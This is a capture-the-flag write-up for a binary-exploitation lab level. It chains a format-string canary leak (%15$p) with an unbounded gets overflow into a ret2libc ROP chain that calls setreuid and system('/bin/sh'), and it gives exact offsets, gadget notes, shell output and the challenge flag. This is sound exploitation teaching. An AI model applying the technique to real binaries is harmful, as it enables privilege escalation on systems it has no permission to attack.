# RainFall level09 — `neuromancer` (canary leak + unbounded gets BOF)

- **Goal**: As `level09`, obtain `/home/flag09/.pass` (uid 1026).
- **Flag**: `kl9th7ox72218n3jlf554eymtlaynogo`
- **Two vulnerabilities**: format string in `console_handshake` (canary leak) + unbounded `gets` overflow in `process_input`.
- **Technique**: leak canary → `gets` overflow → `setreuid(1026,1026)` + `system("/bin/sh")` (no stack pivot).

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak, then re-insert |
| NX | Enabled | ROP |
| PIE | Disabled | libc fixed base |
| CET | Not enforced | ret-based ROP works |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → handle_command → info_leak → console_handshake(format) → process_input(gets)`.

> **Bonus**: `info_leak` prints the runtime `puts@libc` address for free (with ASLR on, that one line computes the base). Unused here since ASLR is off.

---

## 2. The Two Vulnerabilities

```c
// console_handshake — format string (canary = %15$p)
char buf[80]; fgets(buf, 0x40, stdin); printf(buf);

// process_input — unbounded gets overflow
char buf[136]; gets(buf);   // 136 bytes before canary (0x90 - 0x8)
```

Layout:
```
offset   0 : 136 bytes padding
offset 136 : leaked canary (8)
offset 144 : 8 bytes filler (saved rbp)
offset 152 : ROP chain (return address)
```

**Unbounded overflow → the ROP chain lands directly on the real stack → no pivot needed** (the decisive difference from level08).

---

## 3. ROP Chain — `setreuid` + `system`

```
[ret] (alignment, if needed)
setreuid(1026, 1026) ; pop rdi; &"/bin/sh" ; system
```
`setreuid`/`system` via `nm -D`, `/bin/sh` via string search, `pop` gadgets via executable-segment search.

**Design decisions (level07·08 lessons):**
- **No pivot** → ROP directly on the real stack.
- **Choose `system` (not execve)**: the real stack has plenty of room → `do_system` works fine, and `pop rdx` (absent in glibc 2.39) isn't needed. (Rule: real stack → `system`; .bss pivot → `execve`/one_gadget.)
- **`gets` `0x0a` trap**: ensure no `0x0a` in `pop`/`ret` gadgets and fixed libc addresses; if the canary contains `0x0a`, retry. (0x00 is harmless.)
- **`movaps` alignment**: auto-try `ALIGNS=[1,0,2]` (0 this time).

---

## 4. Full attack chain

```
%15$p                      leak: stack canary
136(pad) + canary + 8(saved rbp) + ROP   unbounded gets overflow (no pivot)
ROP from the return address (real stack):
  setreuid(1026,1026) ; pop rdi; &"/bin/sh" ; system
cat /home/flag09/.pass
```

**Result:**
```
canary = 0xc1e11632e443f400
uid=1026(flag09) gid=1012(level09) ...
kl9th7ox72218n3jlf554eymtlaynogo
===DONE===
```

> Implementation is the same subprocess + reader-thread pattern as level06/08: (1) leak `%15$p` → (2) send the canary-restored payload → (3) feed commands to the shell. Only the `movaps` alignment-ret count is auto-tried via `[1,0,2]`.

---

## 5. Likely Q&A

- **Why no pivot?** → `gets` is unbounded → put the ROP chain directly on the real stack.
- **Why system (not execve)?** → Real stack has room → `do_system` works, no `pop rdx` needed. (level08's .bss pivot used execve.)
- **gets 0x0a?** → Exclude 0x0a in gadgets/addresses; if the canary contains it, retry.
- **info_leak?** → Free `puts` runtime address — a backdoor for ASLR-on targets (unused here since ASLR is off).

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- `gets` hazard: https://man7.org/linux/man-pages/man3/gets.3.html
- ret2libc / alignment: https://ir0nstone.gitbook.io/notes/binexp

> **Fact-check**: canary (`%15$p`), padding (136), libc offsets, flag09 uid (1026) — measured on this machine (ASLR off, glibc 2.39).
